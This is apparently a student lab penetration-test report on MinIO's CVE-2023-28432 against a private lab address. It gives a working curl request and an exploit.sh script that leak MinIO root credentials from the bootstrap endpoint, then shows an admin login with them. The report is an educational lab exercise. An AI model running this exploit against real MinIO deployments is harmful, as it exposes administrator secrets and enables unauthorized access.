# Lab 9 - CPEG-671 PenTest Report - MinIO Admin Password Leak (CVE-2023-28432)

## MinIO Site Hosted At: http://10.8.1.15:9001/login

## Initial Recon

Navigating to http://10.8.1.15:9000 redirects to console: http://10.8.1.15:9001/login:

![](/Users/katayama/Library/Application%20Support/marktext/images/265a7f4f5f03edc2682cc60fca4aa5cb7c002959.png)

## Exploit Steps (Proof-of-Concept):

**1. Expose Secrets:**

```bash
curl -sS 'http://10.8.1.15:9000/minio/bootstrap/v1/verify' -d '{}' | jq '.MinioEnv'
```

**Returns:**

```json
{
  "MINIO_ACCESS_KEY_FILE": "access_key",
  "MINIO_CONFIG_ENV_FILE": "config.env",
  "MINIO_KMS_SECRET_KEY_FILE": "kms_master_key",
  "MINIO_ROOT_PASSWORD": "administrator",
  "MINIO_ROOT_PASSWORD_FILE": "secret_key",
  "MINIO_ROOT_USER": "administrator",
  "MINIO_ROOT_USER_FILE": "access_key",
  "MINIO_SECRET_KEY_FILE": "secret_key"
}
```

**2. Test Admin Credentials:**

```roboconf
    MINIO_ROOT_USER: administrator
MINIO_ROOT_PASSWORD: administrator
```

MinIO Login Console: http://10.8.1.15:9001/login

![](/Users/katayama/Library/Application%20Support/marktext/images/1e17bcbeab48c483016decb86385a38314bfb12c.png)

**Admin Logged In - Success!**

![](/Users/katayama/Library/Application%20Support/marktext/images/b80057294dfd2fa08f07aba52593ccbb356b9a3c.png)

## Troubleshooting

If you are having difficulty running the commands, you can simply run the provided `exploit.sh` script:

**exploit.sh**

```shell
#!/usr/bin/env zsh
### REFERENCES ###
# http://10.8.1.15:9001/login
# https://cve.pentestfactory.de/?cve=CVE-2023-28432
# https://nvd.nist.gov/vuln/detail/cve-2023-28432
# https://github.com/minio/minio/security/advisories/GHSA-6xvq-wj2x-3h3q

CMD=(curl -sS 'http://10.8.1.15:9000/minio/bootstrap/v1/verify' -d '{}')

print -P "\n%F{yellow}Testing CVE-2023-28432%f\n"
print -P "%F{green}${CMD}%f\n"
$CMD | jq '.'
```

```bash
chmod +x exploit.sh
```

```bash
./exploit.sh
```

## 

## Background Details on Vulnerability:

* https://cve.pentestfactory.de/?cve=CVE-2023-28432

* https://nvd.nist.gov/vuln/detail/cve-2023-28432

* https://github.com/minio/minio/security/advisories/GHSA-6xvq-wj2x-3h3q


